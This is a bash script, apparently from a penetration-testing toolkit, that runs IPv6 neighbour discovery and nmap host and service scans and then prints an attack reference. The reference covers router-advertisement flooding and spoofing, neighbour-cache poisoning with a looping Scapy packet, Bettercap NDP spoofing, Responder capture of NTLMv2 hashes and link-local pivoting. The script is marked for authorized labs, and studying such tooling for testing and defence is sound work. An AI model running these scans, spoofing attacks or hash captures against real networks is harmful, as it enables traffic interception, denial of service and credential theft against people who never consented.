#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - IPv6 Enumeration & Attack
#
# Usage:
#   ./ipv6_enum.sh <INTERFACE_OR_PREFIX> [OUTPUT_DIR]
#
# Examples:
#   ./ipv6_enum.sh eth0              # scan local segment
#   ./ipv6_enum.sh "2001:db8::/64"  # scan a prefix
#   ./ipv6_enum.sh tun0              # VPN interface
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

INPUT="${1:-eth0}"
OUT="${2:-/tmp/ipv6_$(date +%s)}"

mkdir -p "$OUT"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║         IPv6 ENUMERATION & ATTACK HELPER                ║"
echo "║         Often unfiltered — great pivot path!            ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"

# ─────────────────────────────────────────────
# Phase 1: Detect our IPv6 addresses
# ─────────────────────────────────────────────
label "OUR IPv6 ADDRESSES"
ip -6 addr show 2>/dev/null | grep -E 'inet6|scope' | tee "$OUT/our_ipv6.txt"

# Get link-local address for the interface
LINK_LOCAL=$(ip -6 addr show dev "$INPUT" 2>/dev/null | grep 'fe80' | awk '{print $2}' | cut -d/ -f1 | head -n1)
GLOBAL_ADDR=$(ip -6 addr show dev "$INPUT" 2>/dev/null | grep 'global' | awk '{print $2}' | cut -d/ -f1 | head -n1)

info "Link-local : ${LINK_LOCAL:-not found}"
info "Global     : ${GLOBAL_ADDR:-not found}"
echo

# ─────────────────────────────────────────────
# Phase 2: Neighbor Discovery (find IPv6 hosts)
# ─────────────────────────────────────────────
label "NEIGHBOR DISCOVERY"

info "Sending ICMPv6 router solicitation..."
ping6 -c 3 ff02::1%"$INPUT" 2>/dev/null | tee "$OUT/ping6_multicast.txt" || \
    ping -6 -c 3 "ff02::1%$INPUT" 2>/dev/null | tee "$OUT/ping6_multicast.txt" || \
    warn "ping6 to multicast failed — try manually"

info "Checking neighbor table..."
ip -6 neigh show 2>/dev/null | tee "$OUT/ipv6_neighbors.txt"
NEIGHBOR_COUNT=$(wc -l < "$OUT/ipv6_neighbors.txt" 2>/dev/null || echo 0)
ok "Found $NEIGHBOR_COUNT IPv6 neighbors → $OUT/ipv6_neighbors.txt"
cat "$OUT/ipv6_neighbors.txt"
echo

# ─────────────────────────────────────────────
# Phase 3: IPv6 Host Scanning
# ─────────────────────────────────────────────
label "IPv6 HOST SCANNING"

# Determine prefix to scan
if echo "$INPUT" | grep -q ':'; then
    # Input is a prefix
    PREFIX="$INPUT"
else
    # Input is interface — derive prefix from global address
    if [[ -n "$GLOBAL_ADDR" ]]; then
        PREFIX="${GLOBAL_ADDR%::*}::/64"
    else
        PREFIX="fe80::/10"
        warn "No global IPv6 found — scanning link-local range"
    fi
fi

info "Scanning prefix: $PREFIX"

if command -v nmap >/dev/null 2>&1; then
    info "nmap IPv6 scan (all-nodes multicast + neighbor table)..."
    {
        # Scan neighbors first (confirmed hosts)
        TARGETS=$(ip -6 neigh show 2>/dev/null | awk '{print $1}' | tr '\n' ' ')
        if [[ -n "$TARGETS" ]]; then
            nmap -6 -sV -Pn -T4 --top-ports 100 $TARGETS 2>/dev/null
        fi
    } | tee "$OUT/nmap_ipv6_neighbors.txt"

    info "nmap IPv6 prefix scan..."
    nmap -6 -sn "$PREFIX" --min-rate 5000 2>/dev/null | \
        grep -E 'Nmap scan|Host is up|IPv6' | tee "$OUT/nmap_ipv6_sweep.txt"
    ok "nmap IPv6 scan → $OUT/nmap_ipv6_*.txt"

elif command -v ping6 >/dev/null 2>&1; then
    warn "nmap not found — using ping6 for multicast discovery only"
    ping6 -c 5 "ff02::1%$INPUT" 2>/dev/null | tee "$OUT/ping6_discover.txt"
fi

# ─────────────────────────────────────────────
# Phase 4: IPv6 Service Enumeration on found hosts
# ─────────────────────────────────────────────
label "IPv6 SERVICE ENUMERATION"

IPVN_HOSTS=$(ip -6 neigh show 2>/dev/null | awk '{print $1}' | head -n 10)
if [[ -n "$IPVN_HOSTS" ]]; then
    for HOST6 in $IPVN_HOSTS; do
        info "Scanning: $HOST6"
        nmap -6 -sV -Pn -T4 --top-ports 20 "$HOST6" 2>/dev/null | \
            grep -E 'open|closed|filtered' | head -n 10
    done | tee "$OUT/ipv6_services.txt"
fi

# ─────────────────────────────────────────────
# Phase 5: IPv6 Attack Reference
# ─────────────────────────────────────────────
label "IPv6 ATTACK TECHNIQUES"

echo -e "${GREEN}[1] Router Advertisement Spoofing (Flood / MITM):${NC}"
echo "  # Flood fake RA to become default router (DoS/MITM):"
echo "  flood_router26 $INPUT  # from THC-IPv6"
echo "  atk6-flood_router26 $INPUT"
echo
echo "  # Legitimate RA MITM with fake prefix:"
echo "  fake_router26 $INPUT"
echo

echo -e "${GREEN}[2] Neighbor Advertisement Spoofing (ARP equivalent):${NC}"
echo "  # Poison IPv6 neighbor cache → MITM:"
echo "  atk6-fake_advertise6 $INPUT <TARGET_IPV6> <OWN_MAC>"
echo "  # Or use Scapy:"
echo "  python3 -c \""
echo "  from scapy.all import *"
echo "  sendp(Ether(dst='33:33:ff:00:00:01')/IPv6(dst='ff02::1')/ICMPv6ND_NA(tgt='fe80::1'), iface='$INPUT', loop=1)"
echo "  \""
echo

echo -e "${GREEN}[3] MITM with Bettercap (IPv6 aware):${NC}"
echo "  bettercap -iface $INPUT"
echo "  > net.probe on"
echo "  > net.sniff on"
echo "  > ndp.spoof on"
echo "  > set ndp.spoof.targets <TARGET_IP6>"
echo

echo -e "${GREEN}[4] Responder on IPv6 (LLMNR/NBT-NS → NTLM):${NC}"
echo "  responder -I $INPUT -6 -v"
echo "  # Captures NTLMv2 hashes via IPv6 LLMNR/NBT-NS"
echo "  # Especially effective when IPv6 is unfiltered but IPv4 LLMNR is blocked"
echo

echo -e "${GREEN}[5] DNS over IPv6 (recon):${NC}"
echo "  dig -6 AAAA target.com @<DNSV6_SERVER>"
echo "  nmap -6 -sU -p 53 $LINK_LOCAL%$INPUT"
echo

echo -e "${GREEN}[6] THC-IPv6 Toolkit:${NC}"
echo "  sudo apt install thc-ipv6"
echo "  alive6 $INPUT          # discover live IPv6 hosts"
echo "  detect-new-ip6 $INPUT  # monitor for new IPv6 hosts"
echo "  parasite6 $INPUT       # ARP spoof equivalent"
echo

echo -e "${GREEN}[7] Pivot via IPv6 (often unblocked by firewall):${NC}"
echo "  # SSH over IPv6 link-local:"
echo "  ssh user@${LINK_LOCAL:-fe80::1}%$INPUT"
echo "  # nmap all hosts from neighbor table:"
echo "  nmap -6 -sV \$(ip -6 neigh | awk '{print \$1}' | tr '\n' ' ')"

echo
ok "IPv6 enumeration complete → $OUT"
